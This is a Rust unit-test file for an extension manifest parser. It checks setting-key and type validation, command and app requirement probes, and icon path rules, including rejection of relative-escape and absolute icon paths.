fn settings_bad_key_rejected() {
    for key in ["Token", "", "a-b"] {
        let e = setting_error(&one(key, "string", ""));
        assert!(e.contains("invalid setting key"), "{key:?}: {e}");
    }
}

#[test]
fn settings_duplicate_key_rejected() {
    let body = one("token", "secret", "") + &one("token", "string", "");
    assert!(setting_error(&body).contains("duplicate setting key \"token\""));
}

#[test]
fn settings_unknown_type_rejected() {
    let e = setting_error(&one("n", "number", ""));
    assert!(
        e.contains("unknown type \"number\" (expected string, secret or select)"),
        "{e}"
    );
}

#[test]
fn settings_options_only_on_select() {
    let e = setting_error(&one("s", "string", "options = \"dynamic\"\n"));
    assert!(e.contains("options are for select only"), "{e}");
    for extra in ["", "options = []\n"] {
        let e = setting_error(&one("s", "select", extra));
        assert!(e.contains("a select needs options"), "{extra:?}: {e}");
    }
    let e = setting_error(&one("s", "select", "options = \"other\"\n"));
    assert!(
        e.contains("options must be \"dynamic\" or a list of {value, label}"),
        "{e}"
    );
}

#[test]
fn requirement_probes_parse_and_are_checked() {
    let head = "id = \"x\"\nname = \"X\"\nversion = \"1\"\n";
    let m = parse(&format!(
        "{head}[requires]\ncommands = [\"npx\"]\napps = [\"Google Chrome\"]\n"
    ))
    .unwrap();
    assert_eq!(m.requires.commands, ["npx"]);
    assert_eq!(m.requires.apps, ["Google Chrome"]);
    for bad in [
        "commands = [\"a/b\"]",
        "commands = [\"-x\"]",
        "commands = [\"a b\"]",
        "commands = [\"\"]",
        "apps = [\"../x\"]",
        "apps = [\"a/b\"]",
        "apps = [\".hidden\"]",
        "commands = [\"a\", \"b\", \"c\", \"d\", \"e\", \"f\"]",
    ] {
        assert!(
            parse(&format!("{head}[requires]\n{bad}\n")).is_err(),
            "{bad}"
        );
    }
}

#[test]
fn requirement_probe_finds_a_command_and_an_app() {
    let requires = Requires {
        commands: vec!["sh".into(), "wai-no-such-program-7c1e".into()],
        apps: vec!["Wai No Such App 7c1e".into()],
        ..Requires::default()
    };
    let found = requires.probe();
    assert!(found[0].found.is_some() && !found[0].app);
    assert!(found[1].found.is_none());
    assert!(found[2].found.is_none() && found[2].app);
    if let Ok(dir) = std::fs::read_dir("/Applications")
        && let Some(app) = dir.flatten().find_map(|e| {
            let name = e.file_name().into_string().ok()?;
            name.strip_suffix(".app").map(str::to_owned)
        })
    {
        let requires = Requires {
            apps: vec![app],
            ..Requires::default()
        };
        assert!(requires.probe()[0].found.is_some());
    }
}

fn iconed(api: Option<&str>, icon: &str) -> Result<Manifest, ManifestError> {
    let api = api.map(|a| format!("api = \"{a}\"\n")).unwrap_or_default();
    parse(&format!(
        "{api}id = \"x\"\nname = \"X\"\nversion = \"1\"\nicon = {icon:?}\n"
    ))
}

#[test]
fn icon_needs_api_1_24() {
    assert_eq!(
        iconed(Some("1.24"), "icon.png").unwrap().icon.as_deref(),
        Some("icon.png")
    );
    for api in [None, Some("1.0"), Some("1.23")] {
        assert_eq!(
            iconed(api, "icon.png").unwrap_err(),
            ManifestError::Unknown("icon needs api = \"1.24\" or later".into()),
            "{api:?}"
        );
    }
    assert!(matches!(
        iconed(Some("1.27"), "icon.png"),
        Err(ManifestError::TooOld { .. })
    ));
    assert_eq!(parse(FULL).unwrap().icon, None);
}

#[test]
fn icon_must_be_a_png_inside() {
    for bad in ["../icon.png", "/abs/icon.png", "icon.svg", "icon", ""] {
        assert_eq!(
            iconed(Some("1.24"), bad).unwrap_err(),
            ManifestError::Unknown(format!(
                "icon {bad:?} must be a relative path to a .png inside the extension"
            )),
            "{bad}"
        );
    }
    assert!(iconed(Some("1.24"), "assets/icon.png").is_ok());
}
